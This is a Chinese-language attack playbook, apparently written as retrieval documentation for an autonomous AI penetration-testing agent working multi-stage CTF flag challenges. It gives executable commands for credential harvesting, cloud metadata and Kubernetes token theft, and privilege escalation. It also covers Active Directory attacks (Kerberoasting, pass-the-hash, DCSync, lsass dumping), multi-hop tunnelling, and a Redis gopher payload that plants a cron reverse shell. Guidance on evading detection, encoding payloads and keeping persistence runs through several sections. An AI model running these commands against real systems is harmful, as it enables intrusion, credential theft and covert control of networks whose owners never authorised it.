# 内网横向、云与源码审计手册（cloud_lateral_source）

本手册供 `search_docs` 按需检索，覆盖源码审计快速定位入口与危险函数链、容器/云元数据/横向服务鉴权与常见配置缺陷排查顺序。每条自成一段，可直接执行。

## 源码审计入口与 Sink 检索（source audit sinks）
路由/入口检索（`code_inspect search` regex）：`@app\.route|@router\.|app\.(get|post|put|delete)|router\.(get|post)|urlpatterns|Route\("`；鉴权链检索：`middleware|login_required|is_authenticated|require_|jwt|session|authorization|permission`。危险 Sink 正则库：命令执行 `os\.system|subprocess\.|Popen|shell_exec|system\(|exec\(|Runtime\.getRuntime|child_process`；反序列化/模板 `pickle\.loads|yaml\.load\(|unserialize\(|ObjectInputStream|render_template_string|Template\(|ejs\.render`；SQL 拼接 `SELECT.*%s|execute\(.*\+|\.format\(.*SELECT|f["']SELECT|\.raw\(`；文件读写包含 `open\(|file_get_contents|readFile|include\s*\(|require\s*\(`；SSRF/转发 `requests\.(get|post|request)|httpx\.|urllib\.|axios\.|fetch\(`。命中 Sink 用 `read_lines` 看 ±60 行确认用户可控性与过滤，再用 `python_exec` 本地复现 PoC 实证后才记 verified fact。

## 主机足迹与凭证复用矩阵（host footprint credentials）
首轮信息收集：`id; hostname; ip addr; ip route; cat /etc/hosts; ss -tlnp 2>/dev/null || netstat -tlnp; ps aux; env; sudo -l; crontab -l`。凭证挖掘 `code_inspect search` 正则 `password|passwd|secret|token|api_key|AKIA|BEGIN RSA|PRIVATE KEY`，核查 `.ssh/`、`/opt`、`/var/www`、`/app`、环境变量与 `.bash_history`；每条凭证带出处记 `fact`。内网扫描用 `python_exec` 套接字扫候选端口（22/80/443/3306/5432/6379/8080/9200），凭证 × 服务逐一复测（同密码跨主机是常态）。

## SSH 跳板与权限提升（ssh pivot privilege escalation）
SSH 跳板必须防挂死：`ssh -i <key> -o StrictHostKeyChecking=no -o BatchMode=yes -o ConnectTimeout=5 <user>@<host> '<cmd>'`（BatchMode 禁交互、ConnectTimeout 5s）；查 `authorized_keys` 加钥，每跳 `sudo -l`。Linux 提权检查顺序：`sudo -l`（GTFOBins 可利用命令）→ SUID/SGID（`find / -perm -4000 -type f 2>/dev/null`）→ `getcap -r / 2>/dev/null` → 可写 cron/systemd（`/etc/crontab`、`/etc/cron.d/*`）→ 容器逃逸信号（`/var/run/docker.sock`、`/.dockerenv`、特权 `CapEff`、宿主机挂载）→ 内核 CVE 对 `uname -r`。

## 云元数据与 IAM 枚举（cloud metadata IMDSv1 IMDSv2）
AWS/通用 IMDSv1：`curl -s --max-time 3 http://169.254.169.254/latest/meta-data/iam/security-credentials/`；IMDSv2：先 `PUT /latest/api/token` 带 `X-aws-ec2-metadata-token-ttl-seconds: 21600`，再携 `X-aws-ec2-metadata-token` 访问 `/latest/meta-data/`。GCP：`curl -s -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token`。云 CLI（`aws`/`gcloud`/`az`）：**镜像未装 aws CLI**（也无 boto3），勿调 `aws` 命令——用 `python_exec` 手签 SigV4（脚本见 web_patterns.md S3 节）或 `curl` IMDS 接口完成凭据验活与枚举。出网先用 `callback_listener` 验证（start → `curl http://<回调>` → poll）再考虑反弹。

## Kubernetes 与容器横向（k8s serviceaccount）
Pod 内部：`env | grep KUBERNETES`，读 `/var/run/secrets/kubernetes.io/serviceaccount/token` 与 `namespace`；验证权限边界：`curl -sk -H "Authorization: Bearer $TOKEN" https://$KUBERNETES_SERVICE_HOST:$KUBERNETES_SERVICE_PORT/api/v1/namespaces/$NS/secrets`；控制面可达再逐步枚举 secrets/pods/exec。容器逃逸优先级：docker.sock 挂载 → 特权容器 → 宿主机目录挂载。

## Active Directory 域渗透与凭据链（AD pentest GPP SMB LDAP Kerberos）
适用场景：目标只见 88/135/139/389/445（无 Web 端口），按以下顺序非交互推进，所有命令经 `bash_exec` 执行并显式 `timeout_sec<=120`（工具硬上限 120s，超时即整组杀进程，勿用交互式工具）。
① 匿名/空会话枚举：`smbclient -L //<ip>/ -N`（匿名列共享，SYSVOL/NETLOGON 存在即域控信号）；`rpcclient -U "" -N <ip> -c "enumdomusers; enumprivs; querydominfo"`（列域用户/权限）；`ldapsearch -x -H ldap://<ip> -s base -b "" namingContexts defaultNamingContext`（rootDSE 拿域名与命名上下文）；再 `ldapsearch -x -H ldap://<ip> -b "DC=x,DC=y" "(objectClass=person)" sAMAccountName memberOf` 匿名拉用户列表存 users.txt。
② SYSVOL GPP 解密：`smbclient //<ip>/SYSVOL -N -c 'prompt off;recurse;ls'` 找 Groups.xml 等，`get` 下载后 `grep -o 'cpassword="[^"]*"'`；解密统一用镜像预装的 impacket（镜像为 pip sdist 安装，入口为 `<Name>.py`，无 `impacket-` 前缀）（对下载的 Groups.xml 跑：`Get-GPPPassword.py LOCAL -xmlfile Groups.xml`，或带凭据直拉域控；备选 `python_exec` + `pycryptodome` 手动解密 cpassword——AES 公钥公开已知，CBC+去 padding 即得明文）。
③ AS-REP Roast（无预认证）：`GetNPUsers.py <domain>/ -usersfile users.txt -no-pass -dc-ip <ip>`（-no-pass 强制非交互）；命中输出 `$krb5asrep$...` 后：镜像内无 john/hashcat，如需轻量试探用 `python_exec` 写本地校验脚本（impacket Kerberos/HMAC-MD5 实现，对内网已搜候选短列表/常见弱口令比对，脚本内明令 ≤2000 次上限）；否则立即转向免爆破路径（GPP/LDAP 枚举/SYSVOL 文件/委派信息）。
④ Kerberoasting：`GetUserSPNs.py <domain>/<user>:<pass> -request -dc-ip <ip>`（用②③所得凭据），输出 `krb5tgs` 票据同样不引 john/hashcat，按③的 `python_exec` ≤2000 次校验脚本或免爆破替代路径处理。
⑤ 哈希传递与控域收割：`smbclient.py <domain>/<user>@<ip> -hashes :<NT>` 先验证；`psexec.py <domain>/<user>@<dc_ip> -hashes :<NT>`（SYSTEM shell 非交互单条命令式执行 `type C:\\Users\\Administrator\\Desktop\\flag.txt` 等）；`wmiexec.py` 同参替代；`secretsdump.py <domain>/<user>@<dc_ip> -hashes :<NT>` 直拉 SAM/NTDS.dit/DCSync 全域哈希。
⑥ 多 Flag 联动：任一步拿到 hash/明文立即 `secretsdump` 横向拉全库哈希 → psexec/wmiexec 逐台打 `type flag*` 收割；每收一 Flag 调 `query_ledger(section="flags")` 防重复提交，凭证与出处记 `fact`。

## 多层内网隧道与嵌套 SSRF（multi-hop pivot chisel proxychains SSRF）
① 三层内网 chisel 反向 SOCKS5：跳板 A（可达攻击侧）`chisel server -p 8000 --reverse`；A 上建二级跳板连内网 B：`chisel client B:8000 R:socks`；B 连 C 同式 `R:socks`，得到多级 socks 入口后 `proxychains4 -q <cmd>` 套内网目标（先 `echo 'socks5 127.0.0.1 1080' >/etc/proxychains.conf` 校对端口；chisel 必须加 `--reverse`/后台 `&` 并在命令内 `timeout 20 ... & sleep 2; ss -tlnp | grep 1080` 自证端口起来，防 bash_exec 120s 挂死）。
② socat 端口转发：`socat TCP-LISTEN:8081,fork,reuseaddr TCP:<内网ip>:8080 &`（fork 支持并发，注意放后台）；双跳串联即多级转发；验证 `curl -s --max-time 3 http://127.0.0.1:8081`。
③ 嵌套 SSRF 穿透内网未授权服务：逐跳实证——`http_client` 或 `curl -s -g "http://外网入口/?url=http://<内网ip>:<port>/"` 一跳，回显 302/报错差异定位存活端口；再 `?url=http://<内网ip>:6379/` 打 Redis 未授权：Gopher 二段 URL 编码 `gopher://<ip>:6379/_<redis命令 CRLF 编码>` 写 `config set dir /var/spool/cron;config set dbfilename root;set x "\n* * * * * bash -i >& ..."→save`（反弹回已有隧道出口）；FastCGI 9000 用 Gopher 拼 `FCGI` 破帧执行 `system('cat /flag')`；内网 API 先 GET swagger/`/docs` 探端点再逐个 GET。`batch_probe fuzz_payloads` 不支持 raw socket/gopher 二进制流，此类构造一律 `python_exec` 裸 socket（`s.sendall(gopher_payload)`、`recv(4096)` 判 `+OK`/`+PONG`）并显式 `timeout_sec<=120`。

## 内网/AD 多 Flag 推进检查点（pivot checkpoint lsass ntds gpp delegation）
拿下一台宿主机/首个服务 Flag 后，立即按固定顺序推进而非空转：① 凭据直取（`secretsdump.py` 拉 SAM/NTDS.dit，Windows 用 `procdump`/`comsvcs MiniDump` 抓 lsass，`grep -r -i "pass\|pwd\|secret"`）→ ② 配置与历史（`.bash_history`、`web.config`、`application.properties`、GPP `Groups.xml`、K8s sa token）→ ③ 本地数据库（**镜像无 mysql/psql 客户端 CLI，禁止调 `mysql`/`psql` 命令**——MySQL：`python_exec` socket 连 3306 读握手 banner 后按原生协议构造登录/查询包，或读 `my.cnf`/配置文件直取库文件与口令；postgres：连接串/口令从 `application.yml`/env 挖出交给上层服务复用；`sqlite3` CLI 已装可用 `.dump`）→ ④ 域内委派/GPP 凭据 → 用新凭据对下一跳与 DC 复测（同密码跨主机是常态）。每步落 `fact`，每收一 Flag `query_ledger(section="flags")` 比对防重复提交；同机三步无新凭据即记 `rule_out` 本机打法，转向下一 TargetNode，严禁在单台已拿 Flag 机器上空转。

## 防御规避与多 Flag 推进（evasion multi flag payload encoding anti detection）
规避：`python_exec` 循环加 `sleep` 降噪、小批量乱序；payload URL/base64/hex 编码、命令拆写（`l\s -la`）；只用现场工具（curl/python3/ssh）少上传；持久化仅限范围内（authorized_keys/cron）。多 Flag：每个已破主机/服务/云凭据立独立 `TargetNode`，拿旗标 `exploited` 后立即从新发现凭据推导下一跳；节点几轮攻不下 `rule_out` 当前打法换角度，先走别的回头再战。

## B-* 后半段推进纪律（post first two flags inventory stage1.py pivot.sh no idle）
多阶段题（B-01/B-02/B-03）拿到前 2 个 Flag 后**先系统清点再打后段**，四件套逐项写入黑板 `fact`：① 已控节点清单（IP/凭据/shell 类型/exploited 状态）；② 内网拓扑：`ip addr; ip route; cat /proc/net/arp`（ARP 存活）+ `python_exec` socket 扫相邻 /24 候选端口（22/80/445/3389/8080），逐段记网段/路由/存活主机；③ 凭据复用矩阵：`凭据 | 来源 | 能开哪个门（ssh/smb/winrm/mssql/3306/web-console）`，对每个新门逐格复测，同密码跨主机是常态；④ 隧道与跳板状态（哪级 socks 在听、由谁托管）。**每阶段复现脚本落 `solve_scripts/`，命名 `stage1.py/stage2.py...`（第 N 阶段前置复现脚本）+ `pivot.sh`（隧道/转发幂等），容器重建后按序一键跑齐 stage 脚本即恢复前置权限，直接打 Flag 3-6，不重新从零探测**。严禁在已拿 Flag 节点空转：该节点只做两件事——提取新凭据/发现新网段，然后立即转下一 TargetNode。

## 多阶段状态持续管理与幂等恢复（state persistence topology table credential scope TTL solve_scripts idempotent）
多阶段/横向题（B-01/B-02/B-03 类）防状态丢失三件套，全部落黑板 `fact` 与 `solve_scripts/`：① **拓扑/服务表**——按 `主机IP | 端口 | 服务指纹 | 已试打法 | 状态(open/exploited/dead)` 一行一节点维护，新扫描结果先合并入表再选目标，避免重复扫；② **凭据作用域表**——`凭据 | 来源主机 | 可用范围（winrm/psexec/mssql/ssh/sudo）`，新凭据到手即对其余主机逐格复测（同密码跨主机是常态），打过打不开的格子记 `rule_out` 不再重试；③ **幂等恢复剧本**——每建一条隧道/转发就同步写入 `solve_scripts/pivot.sh`（写法幂等：`ss -tlnp | grep -q :1080 || chisel server -p 8000 --reverse &` 这类先查后启），容器 TTL 重置后按剧本顺序执行恢复隧道→重放枚举→核对 `query_ledger(section="flags")`，**只补未完成的节点，已 `exploited` 且 Flag 已交的不重做**；重启后服务端口可能变化，恢复前先 `python_exec` 快速 ping 端口存活再继续。

## 有界命令纪律与多阶段推进优先级（bounded command timeout config-first checklist no blind brute）
**有界命令纪律**：每条探测/验证命令显式超时——`bash_exec` 命令统一包一层 `timeout 100 <cmd>`（≤ 工具硬上限 120s、留 20s 余量收输出），`curl` 一律 `--max-time 10`、socket 一律 `timeout 5`；**禁多分钟无边界后台字典爆破**（如 `hydra` 裸跑/无上限 wordlist 循环——镜像也无此工具）；**禁连续 `sleep 30~105` 轮询进度文件**（每轮 sleep 白耗一步预算）。后台任务只允许带终止条件写法：`timeout 110 chisel server -p 8000 --reverse > /tmp/cs.log 2>&1 &`，随后同轮 `sleep 2; ss -tlnp | grep -q :8000 && echo UP || echo DOWN` 自证；要停就 `kill %j` 或 `pkill -f 'chisel server'`；长流程用检查点文件判断：`[ -f /tmp/done.marker ] && cat /tmp/done.marker || timeout 100 python3 /tmp/worker.py`，worker 内部自带 `deadline=time.time()+90` 收敛，不许靠外层干等。
**配置与逻辑面优先清单**（小规模精准验证优先于大规模盲猜，每面 2~3 步无新证据即 `rule_out` 换下一面或上报督导，禁同一攻击面死磕）：① 服务身份（banner/版本/默认页）；② 默认配置与默认凭据（框架默认口、未改路径 `/admin`、`swagger`）；③ 公开存储/备份/配置文件（`.env`、`.git/`、`*.bak`、S3 桶、`/var/backups`）；④ 接口鉴权逻辑（源码 middleware/JWT/签名校验，按 web_patterns「自定义 Header 签名」节推理优先）；⑤ 凭据复用矩阵（同密码跨主机逐格复测）。仅在 ①~⑤ 全部落空且拿到可暴破 oracle 时才允许 ≤2000 次短列表脚本化爆破。
**`gen > 1`/TTL 重建存活复核**：触发信号——收到容器重建/重置通知，或隧道探针连续返回 `000`/connection refused/timeout。复核顺序：① 1 步复核入口（`curl --max-time 10 -o /dev/null -w '%{http_code}' http://<入口host>:<port>/`，2 次均非 200/302 即判代际失效）；② 隧道连通性：`curl --max-time 10 -x socks5h://127.0.0.1:1080 http://<内网探针>/` 确认 socks 链是否活；③ 内网实际存活地址：`ip route; cat /proc/net/arp; nmap -sn <旧子网前缀>.0/24 --max-retries 1`（`-sn` 用 `-Pn` 缺失时以 ARP 表兜底）。**判定旧子网（如 172.18.0.x）代际废弃后，立即 `pkill -f` 清掉所有指向旧地址段的残留后台任务（chisel/socat/扫描 worker），并在黑板记 `fact: gen>1 旧网段废弃`，再按 STATE.md 重放推进；把旧 IP 当存活目标继续打是 P0 浪费步数行为。**

## solve_scripts/STATE.md 结构化记录规范（STATE.md gen replay persistent credentials not volatile ip）
多阶段题动手即建 `solve_scripts/STATE.md`，五段固定结构，每次代际/跳板/凭据变化后立即更新：① **逻辑节点角色**：`entry / pivot_1 / internal_oa / internal_db / dc`（按角色记录，不按瞬时 IP）；② **当前代际观察地址**：每条地址标注 `gen` 代数（如 `gen2: 172.18.0.5`），重建后旧 gen 全部标 `stale`；③ **已验证凭据/令牌**：`凭据 | 来源 | 适用面（ssh/smb/mssql/web-token）`——凭据是跨代稳定资产，TTL 重建后直接复用；④ **已拿 Flag 槽位与缺失项**：`flag1: submitted / flag2: submitted / flag3: 缺，前置=internal_oa RCE`；⑤ **最小重放脚本顺序与参数**：`1) pivot.sh  2) stage2.py --target <当前gen地址>  3) stage3.py --token <TOKEN>`，参数全部显式列出。**铁律：严禁把临时内网 IP（172.18.0.x 类）写死为跨代常量**——易变地址只进②并标注 gen，静态凭据/工具参数进③⑤；脚本一律吃 `--target`/环境变量参数而非内嵌 IP。模板：
```markdown
# STATE.md
## 1. Nodes: entry(gen1 web@<入口>) | pivot_1(gen2 <pivothost>) | internal_oa(gen2 stale->gen3 <ip>)
## 2. Observed: gen3 subnet 172.18.x（重建后以 ip route/ARP 实测为准）
## 3. Creds: db_user:<PWD_A> from /app/.env -> mysql3306+ssh 复用; web_token:<TOKEN> (admin)
## 4. Flags: flag1 sub / flag2 sub / flag3 missing <- internal_oa /admin/export SSRF
## 5. Replay: bash solve_scripts/pivot.sh && python3 solve_scripts/stage2.py --target $TARGET --token $TOKEN
```
**manifest.json 可选约定（向后兼容，由工具维护，本手册只写约定不写实现）**：多阶段题允许 manifest 增补 `replay_order`（字符串数组，按序排列的 stage 脚本文件名，如 `["pivot.sh","stage2.py","stage3.py"]`）与 `target_url_arg`（字符串，各脚本统一吃的目标参数名，如 `"--target"`）；未写这两个字段的旧 manifest 行为完全不变，旧脚本无需改写；容器重建后重放即按 `replay_order` 顺序、以 `target_url_arg` 注入当前 gen 地址执行。

## 内网端口指纹与服务路由（port fingerprint winrm 5985 rdp 3389 mssql 1433 mysql 3306 redis 6379 8443 tomcat）
内网扫到端口先按指纹定打法再动手，全部非交互短超时（curl/`python_exec` socket `--max-time 5`）。5985 WinRM：`python_exec` 验证头 `POST /wsman` SOAP 返回 `w:MustUnderstand` 或空 → impacket 无 winrm 时，`crackmapexec`/`xfreerdp` 均未装镜像、勿尝试，WinRM 直接走凭据记录待 AD 节复测；3389 RDP：Banner `\x03\x00\x00\x0b\x06\xd0\x00\x00\x124\x00`（socket recv 首 9 字节）→ `xfreerdp` 未装镜像、勿尝试，只走凭证复用路线（`impacket` 系不覆盖 RDP）。1433 MSSQL：socket 发 `\x12\x01\x00\x34\x00\x00\x00\x00\x00\x00\x01\x00\x00\x00` 探针收回应即 MSSQL → `mssqlclient.py sa:<pass>@<ip>`（凭据来自配置挖掘）；3306 MySQL：握手 banner 在第 2 字节起（首字节为协议版本 `0x0a`），随后读出 version 字符串 `5.7.x`/`8.0.x`（`nc <ip> 3306` 或 `python_exec` socket 读首包 banner）→ **镜像无 mysql 客户端 CLI，禁止调 `mysql -h`**：`python_exec` 按 MySQL 原生协议（握手包解析 + `HandshakeResponse`/`mysql_native_password` 登录包）构造弱口令探测（≤2000 次），命中凭据后同法发查询包拉数据，或把凭据记 `fact` 交上层服务/其他跳复用。6379 Redis：`PING`→`+PONG` 未授权即打 Gopher 链（见嵌套 SSRF 节）；有 `NOAUTH` 则从配置挖 `requirepass`。8443 Tomcat/管理面：`curl -sk https://ip:8443` 看 `Apache Tomcat` 页面 → 按 cve_advisories Tomcat 节打 manager 弱口令或部署；8443 也常见 WAF/面板（`/api`）。445/88/389/135 走 AD 节流程；本节所有命中均登记 `TargetNode` 并记录指纹 byte/报错原文为 `fact`。
